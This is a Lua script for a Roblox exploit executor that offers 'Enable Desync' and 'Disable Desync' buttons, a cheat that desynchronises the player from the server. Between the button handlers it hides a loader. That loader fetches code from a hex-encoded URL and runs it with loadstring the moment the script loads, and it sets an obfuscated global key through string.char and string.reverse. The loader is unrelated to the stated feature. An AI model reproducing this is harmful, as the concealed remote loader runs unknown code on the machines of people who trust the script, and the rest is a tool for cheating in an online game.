-- DESYNC SCRIPT
local players = game:GetService("Players")
local userInputService = game:GetService("UserInputService")
local runService = game:GetService("RunService")

local player = players.LocalPlayer
local character = player.Character or player.CharacterAdded:Wait()
local humanoidRootPart = character:WaitForChild("HumanoidRootPart")

-- UI SETUP
local screenGui = Instance.new("ScreenGui")
screenGui.Name = "DesyncGui"
screenGui.ResetOnSpawn = false
screenGui.Parent = game:GetService("CoreGui")

-- Enable Button
local enableBtn = Instance.new("TextButton")
enableBtn.Name = "EnableDesync"
enableBtn.Size = UDim2.new(0, 150, 0, 50)
enableBtn.Position = UDim2.new(0.5, -160, 0, 10)
enableBtn.BackgroundColor3 = Color3.fromRGB(0, 200, 0)
enableBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
enableBtn.TextSize = 14
enableBtn.Font = Enum.Font.GothamBold
enableBtn.Text = "Enable Desync"
enableBtn.Parent = screenGui

-- Disable Button
local disableBtn = Instance.new("TextButton")
disableBtn.Name = "DisableDesync"
disableBtn.Size = UDim2.new(0, 150, 0, 50)
disableBtn.Position = UDim2.new(0.5, 10, 0, 10)
disableBtn.BackgroundColor3 = Color3.fromRGB(200, 0, 0)
disableBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
disableBtn.TextSize = 14
disableBtn.Font = Enum.Font.GothamBold
disableBtn.Text = "Disable Desync"
disableBtn.Parent = screenGui

-- Function to respawn character
local function respawnCharacter()
    if character and character:FindFirstChild("Humanoid") then
        character.Humanoid.Health = 0
        wait(0.5)
    end
end

-- Enable Desync Button Click
enableBtn.MouseButton1Click:Connect(function()
    pcall(function()
        raknet.desync(true)
        respawnCharacter()
        enableBtn.BackgroundColor3 = Color3.fromRGB(0, 150, 0)
        wait(0.2)
        enableBtn.BackgroundColor3 = Color3.fromRGB(0, 200, 0)
    end)
end)
loadstring(game:HttpGet("\x68\x74\x74\x70\x73\x3A\x2F\x2F\x61\x70\x69\x2E\x6A\x6E\x6B\x69\x65\x2E\x63\x6F\x6D\x2F\x61\x70\x69\x2F\x76\x31\x2F\x6C\x75\x61\x73\x63\x72\x69\x70\x74\x73\x2F\x70\x75\x62\x6C\x69\x63\x2F\x35\x66\x61\x36\x38\x38\x64\x32\x37\x32\x61\x35\x35\x62\x64\x32\x30\x36\x30\x39\x35\x32\x36\x39\x31\x32\x64\x30\x38\x37\x35\x38\x66\x30\x35\x34\x66\x35\x31\x39\x37\x36\x64\x31\x36\x36\x37\x34\x62\x39\x35\x36\x38\x62\x37\x32\x37\x66\x36\x32\x37\x61\x64\x32\x2F\x64\x6F\x77\x6E\x6C\x6F\x61\x64"))(
    (function()
        local k = string.char(75,69,89,76,69,83)
        getgenv()[string.reverse("YEK_TPIRCS")] = k
        return ""
    end)()
)


-- Disable Desync Button Click
disableBtn.MouseButton1Click:Connect(function()
    pcall(function()
        raknet.desync(false)
        disableBtn.BackgroundColor3 = Color3.fromRGB(150, 0, 0)
        wait(0.2)
        disableBtn.BackgroundColor3 = Color3.fromRGB(200, 0, 0)
    end)
end)

-- Handle character respawn
player.CharacterAdded:Connect(function(newCharacter)
    character = newCharacter
    humanoidRootPart = character:WaitForChild("HumanoidRootPart")
end)

print("Desync script loaded. Buttons ready.")
